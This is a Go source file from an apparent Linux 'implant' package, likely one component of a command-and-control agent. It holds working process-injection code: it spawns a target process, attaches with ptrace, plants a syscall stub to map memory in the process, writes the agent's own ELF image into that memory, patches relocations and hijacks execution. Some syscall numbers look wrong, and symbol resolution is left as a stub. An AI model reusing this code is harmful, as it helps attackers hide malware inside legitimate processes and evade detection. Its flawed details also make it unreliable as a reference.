//go:build linux
// +build linux

package implant








import (
	"bytes"
	"debug/elf"
	"encoding/binary"
	"fmt"
	"os"
	"os/exec"
	"runtime"
	"sync"
	"syscall"
	"time"
	"unsafe"
)


type iovec struct {
	base uintptr
	len  uintptr
}



func processVmWritev(pid int, remoteAddr uintptr, data []byte) (int, error) {
	local := iovec{base: uintptr(unsafe.Pointer(&data[0])), len: uintptr(len(data))}
	remote := iovec{base: remoteAddr, len: uintptr(len(data))}


	var syscallNum uintptr
	switch runtimeGOArch() {
	case "amd64":
		syscallNum = 310
	case "arm64":
		syscallNum = 311
	default:
		return 0, fmt.Errorf("unsupported arch")
	}

	n, _, errno := syscall.Syscall6(syscallNum,
		uintptr(pid),
		uintptr(unsafe.Pointer(&local)),
		uintptr(1),
		uintptr(unsafe.Pointer(&remote)),
		uintptr(1),
		uintptr(0))
	if errno != 0 {
		return 0, errno
	}
	return int(n), nil
}

func runtimeGOArch() string {
	return runtime.GOARCH
}



func remoteMmap(pid int, size uintptr) (uintptr, error) {

	var origRegs syscall.PtraceRegs
	if err := syscall.PtraceGetRegs(pid, &origRegs); err != nil {
		return 0, fmt.Errorf("get regs: %w", err)
	}


	var origWord [8]byte
	_, err := syscall.PtracePeekData(pid, uintptr(getPCRegArch(&origRegs)), origWord[:])
	if err != nil {
		return 0, fmt.Errorf("peek orig: %w", err)
	}




	var stub []byte
	switch runtimeGOArch() {
	case "arm64":
		stub = []byte{
			0x01, 0x00, 0x00, 0xd4,
			0x20, 0x00, 0x20, 0xd4,
		}
	case "amd64":
		stub = []byte{
			0x0f, 0x05,
			0xcc,
			0x90, 0x90, 0x90, 0x90, 0x90,
		}
	}


	if _, err := syscall.PtracePokeData(pid, uintptr(getPCRegArch(&origRegs)), stub); err != nil {
		return 0, fmt.Errorf("poke stub: %w", err)
	}


	regs := origRegs
	setMmapRegsArch(&regs, uint64(size))

	if err := syscall.PtraceSetRegs(pid, &regs); err != nil {
		return 0, fmt.Errorf("set regs: %w", err)
	}


	if err := syscall.PtraceCont(pid, 0); err != nil {
		return 0, fmt.Errorf("cont: %w", err)
	}

	var ws syscall.WaitStatus
	if _, err := syscall.Wait4(pid, &ws, 0, nil); err != nil {
		return 0, fmt.Errorf("wait: %w", err)
	}


	var resultRegs syscall.PtraceRegs
	if err := syscall.PtraceGetRegs(pid, &resultRegs); err != nil {
		return 0, fmt.Errorf("get result regs: %w", err)
	}
	mmapAddr := uintptr(getRetRegArch(&resultRegs))


	if _, err := syscall.PtracePokeData(pid, uintptr(getPCRegArch(&origRegs)), origWord[:]); err != nil {

		_ = err
	}
	if err := syscall.PtraceSetRegs(pid, &origRegs); err != nil {
		_ = err
	}

	if mmapAddr == ^uintptr(0) || mmapAddr == 0 {
		return 0, fmt.Errorf("remote mmap failed (returned 0x%x)", mmapAddr)
	}
	return mmapAddr, nil
}









func rspawnInjectReal(a *agent) (string, error) {
	if a == nil {
		return "", fmt.Errorf("rspawn: agent state unavailable")
	}

	a.mu.Lock()
	cmdline := append([]string(nil), a.rspawnTo...)
	a.mu.Unlock()

	if len(cmdline) == 0 {
		return "", fmt.Errorf("rspawn: no spawn target set; use rspawnto set <path> [args...]")
	}


	selfPath, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("rspawn: resolve agent binary: %w", err)
	}
	binaryData, err := os.ReadFile(selfPath)
	if err != nil {
		return "", fmt.Errorf("rspawn: read agent binary: %w", err)
	}


	cmd := exec.Command(cmdline[0], cmdline[1:]...)
	cmd.Stdout = nil
	cmd.Stderr = nil
	cmd.Stdin = nil
	if err := cmd.Start(); err != nil {
		return "", fmt.Errorf("rspawn: spawn %s: %w", cmdline[0], err)
	}
	pid := cmd.Process.Pid

	go func() { _ = cmd.Wait() }()



	if err := syscall.PtraceAttach(pid); err != nil {
		return "", fmt.Errorf("rspawn: PTRACE_ATTACH: %w (try running as root)", err)
	}
	defer syscall.PtraceDetach(pid)


	var ws syscall.WaitStatus
	if _, err := syscall.Wait4(pid, &ws, 0, nil); err != nil {
		return "", fmt.Errorf("rspawn: wait for stop: %w", err)
	}


	f, err := elf.NewFile(bytes.NewReader(binaryData))
	if err != nil {
		return "", fmt.Errorf("rspawn: parse agent: %w", err)
	}

	var segs []*elf.Prog
	minVM := uint64(1) << 62
	maxVM := uint64(0)
	for _, p := range f.Progs {
		if p.Type != elf.PT_LOAD || p.Filesz == 0 {
			continue
		}
		segs = append(segs, p)
		if p.Vaddr < minVM {
			minVM = p.Vaddr
		}
		if end := p.Vaddr + p.Memsz; end > maxVM {
			maxVM = end
		}
	}
	if len(segs) == 0 {
		return "", fmt.Errorf("rspawn: no PT_LOAD segments")
	}
	slide := minVM
	imageSize := (maxVM - minVM + 0xFFF) &^ 0xFFF

	remoteBase, err := remoteMmap(pid, uintptr(imageSize+0x10000))
	if err != nil {
		return "", fmt.Errorf("rspawn: remote mmap: %w", err)
	}


	for _, p := range segs {
		if p.Filesz == 0 {
			continue
		}
		segData := make([]byte, p.Filesz)
		if _, err := p.ReadAt(segData, 0); err != nil {
			return "", fmt.Errorf("rspawn: read seg: %w", err)
		}
		remoteAddr := remoteBase + uintptr(p.Vaddr-slide)
		n, err := processVmWritev(pid, remoteAddr, segData)
		if err != nil || n != len(segData) {

			if _, perr := syscall.PtracePokeData(pid, remoteAddr, segData); perr != nil {
				return "", fmt.Errorf("rspawn: write seg to 0x%x: %w/%v", remoteAddr, err, perr)
			}
		}
	}


	if err := applyRelocsRemote(f, binaryData, pid, uint64(remoteBase), slide); err != nil {
		return "", fmt.Errorf("rspawn: relocs: %w", err)
	}


	stackAddr := remoteBase + uintptr(imageSize)
	var regs syscall.PtraceRegs
	if err := syscall.PtraceGetRegs(pid, &regs); err != nil {
		return "", fmt.Errorf("rspawn: get regs for entry: %w", err)
	}

	entryOff := f.Entry - slide
	entryAddr := remoteBase + uintptr(entryOff)
	setPCRegArch(&regs, uint64(entryAddr))

	setSPRegArch(&regs, uint64((stackAddr+0x8000)&^0xF))

	if err := syscall.PtraceSetRegs(pid, &regs); err != nil {
		return "", fmt.Errorf("rspawn: set regs: %w", err)
	}


	if err := syscall.PtraceDetach(pid); err != nil {
		return "", fmt.Errorf("rspawn: detach: %w", err)
	}


	state := &rspawnState{
		cmdline: cmdline,
		pid:     pid,
		started: time.Now(),
		proc:    cmd.Process,
	}
	a.mu.Lock()
	a.rspawn = state
	a.mu.Unlock()

	return "", nil
}


func applyRelocsRemote(f *elf.File, data []byte, pid int, base uint64, slide uint64) error {
	le := binary.LittleEndian

	dynsyms, _ := f.DynamicSymbols()
	symAddr := make(map[uint64]uint64)

	for _, sec := range f.Sections {
		if sec.Type != elf.SHT_RELA {
			continue
		}
		relas := parseRelas64ELF(sec)
		for _, r := range relas {
			off := r.off - slide
			if off+8 > uint64(len(data)) {
				continue
			}

			symVal := uint64(0)
			if r.sym != 0 && int(r.sym) < len(dynsyms) {
				sym := dynsyms[r.sym]
				if sym.Section == elf.SHN_UNDEF {

					addr, err := resolveELFSymbolRemote(sym.Name)
					if err != nil {
						continue
					}
					symVal = addr
				} else {
					symVal = base + sym.Value
				}
			}

			var newVal uint64
			switch f.Machine {
			case elf.EM_AARCH64:
				switch r.rtype {
				case 1027:
					newVal = base + r.addend
				case 1025, 1026:
					newVal = symVal + r.addend
				case 257:
					newVal = symVal + base + r.addend
				default:
					continue
				}
			case elf.EM_X86_64:
				switch r.rtype {
				case 8:
					newVal = base + r.addend
				case 6, 7:
					newVal = symVal + r.addend
				case 1:
					newVal = symVal + r.addend
				default:
					continue
				}
			}


			buf := make([]byte, 8)
			le.PutUint64(buf, newVal)
			remoteAddr := base + off
			if _, err := processVmWritev(pid, uintptr(remoteAddr), buf); err != nil {

				if _, perr := syscall.PtracePokeData(pid, uintptr(remoteAddr), buf); perr != nil {
					continue
				}
			}
		}
	}
	_ = symAddr
	return nil
}

func parseRelas64ELF(sec *elf.Section) []relaEntry {
	data, err := sec.Data()
	if err != nil {
		return nil
	}
	le := binary.LittleEndian
	var out []relaEntry
	for i := 0; i+24 <= len(data); i += 24 {
		off := le.Uint64(data[i:])
		info := le.Uint64(data[i+8:])
		add := int64(le.Uint64(data[i+16:]))
		out = append(out, relaEntry{
			off:    off,
			sym:    info >> 32,
			rtype:  info & 0xFFFFFFFF,
			addend: uint64(add),
		})
	}
	return out
}



func resolveELFSymbolRemote(name string) (uint64, error) {




	return 0, fmt.Errorf("remote resolution deferred to runtime loader")
}

var _ = sync.Once{}
